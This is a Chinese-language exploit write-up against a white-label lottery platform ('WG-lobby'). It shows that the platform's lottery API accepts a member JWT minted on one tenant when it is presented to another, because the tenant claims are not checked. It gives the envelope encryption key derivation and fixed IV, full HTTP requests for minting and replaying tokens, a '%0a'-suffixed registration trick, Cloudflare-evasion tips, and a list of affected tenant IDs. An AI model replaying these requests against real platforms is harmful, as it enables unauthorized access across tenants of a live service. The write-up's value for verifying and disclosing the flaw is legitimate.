# WG-lobby 白标盘 wgLottery 跨租户票根接受（HS256 只校签名，不校 sc/cc）

## 0. 结论

`/hall/lotteryApi/v1/lottery/betList` 的 `wgLotteryToken`（HS256 JWT）只做签名校验，
payload 中的租户 claim `sc`（siteCode）与币种 claim `cc`（currency）**完全不参与鉴权**。
同一集群（同一签名密钥）内，任一租户签发的 `at=2` 会员票根在其它租户的彩票 API 上被直接接受，
且保留会员语义（回 `code=1` + `cancelSwitch=1`）。

数据面仍严格按票根自身的 `ua` 取数，body/头里的 `ua`/`userIdx`/`userId` 无效，
因此直接危害是**认证边界共享（跨租户越权入口）**，不必然等于跨租户数据读取。

## 1. 前置

- 目标为 WG-lobby 系白标盘：`/hall` 前缀、客户端可控 `siteCode` 头、AES-128-CBC chipher 信封、
  `x-version: 9`、`Content-Type: text/plain`。
- 信封参数（会话维度）：`key = md5(session_key + uid)[:16]`，`IV = "5421698523412578"`，
  AES-128-CBC + ZeroPad + base64。
- 持有一个同集群租户的真会员会话（`account_type=2` 的 `session_key` + `uid`），
  可通过该租户的 `member/register%0a` 或 `member/login` 取得（属本系列既有能力）。
- 网络：`requests(trust_env=False)` / `curl --noproxy '*'`，否则代理页会造成假 200。

## 2. Step 1 — 在源租户免费铸造票根

```
POST https://<1517_HOST>/hall/api/gameCenter/wgLottery/freshToken
siteCode: 1517
currency: CNY
token: <1517 session_key>
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

[AES-128-CBC(key=md5(session_key+uid)[:16], IV=5421698523412578, ZeroPad, base64) of "{}"]
```

回显：`HTTP 200 / ~492B`，`{"code":1,"data":{"token":"eyJ..."}}`。

解 JWT 中段（base64url）得 payload：

```json
{"id": <会员id>, "un": "<账号名>", "ua": "<会员uid>", "sc": "1517", "cc": "CNY", "at": "2", "exp": <ts>}
```

`at=2` 即会员身份；该票根换取不需要任何额外权限。

## 3. Step 2 — 打到另一个租户

```
POST https://<1619_HOST>/hall/lotteryApi/v1/lottery/betList
siteCode: 1619
currency: CNY
x-version: 9
wgLotteryToken: <Step 1 的 1517 票根>
Content-Type: text/plain

{"gameType":"133001","page":1,"pageSize":10}
```

命中回显（HTTP 200 / 218B）：

```json
{"code":1,"msg":"","data":{"list":[],"cancelSwitch":1,
 "pagination":{"total":0,"page":0,"rowSize":0},
 "totalBetAmount":0,"totalWinAmount":0}}
```

`code=1` + 会员语义字段 `cancelSwitch` 出现 = 跨租户票根被接受。
`pageSize` 改 50 响应逐字节同构，说明这只是认证入口。

## 4. Step 3 — 阴性对照（必做）

同一 URL **不带** `wgLotteryToken`，或带一枚伪造 HS256 JWT：

```
POST https://<1619_HOST>/hall/lotteryApi/v1/lottery/betList
siteCode: 1619
currency: CNY
x-version: 9
Content-Type: text/plain

{"gameType":"133001","page":1,"pageSize":10}
```

回显：`HTTP 200 / 81B`，`{"code":71010000,"msg":"token校验失败"}`。

只有「对照被拒 + 跨租户票根 code=1」同时成立才算本条；
两者都 code=1 说明接口默认放行，属于另一类问题。

## 5. Step 4 — 数据作用域（先测，再写结论）

在 body 中追加他人对象键：

```json
{"gameType":"133001","page":1,"pageSize":10,
 "ua":"<他人uid>","userIdx":"<他人uid>","userId":"<他人uid>"}
```

响应与基线逐字节同构（218B / `list=[]` / `total=0`）。
说明服务端始终按票根内 `ua` 取数，`body` 对象键不参与越权 ——
本轮在目标租户上该 `ua` 无投注记录，故未取得任何客户数据。

## 6. 失败原因排查

| 现象 | 原因 |
|---|---|
| `71010000 token校验失败`（带票根） | 源租户与目标租户的彩票服务不在同一签名密钥集群 |
| `71010000`（不带票根） | 正常，阴性对照应如此 |
| 403 / Cloudflare 挑战 | 源 IP 级拦截，需换出口或用同池落地域 |
| 200 但返回 HTML / 代理页 | 未加 `--noproxy '*'` / `trust_env=False` |
| `code=1` 但 `list=[]`、`total=0` | 不是失败，是数据作用域正确（该 ua 在目标租户无数据） |

## 7. 影响面

同一签名集群已观察到至少 4 个租户共享该彩票认证边界（含 101 / 1517 / 1619 / 3316），
与同集群既有的彩票认证边界问题（已挂起 finding）同源。
拿到任一租户会员票根后，可对集群内任意租户的 `/hall/lotteryApi/v1/lottery/*`
逐个重放同一票根（只需把 `siteCode`/`currency` 换成目标租户已启用值，JWT 里的 `sc`/`cc` 不需要改）。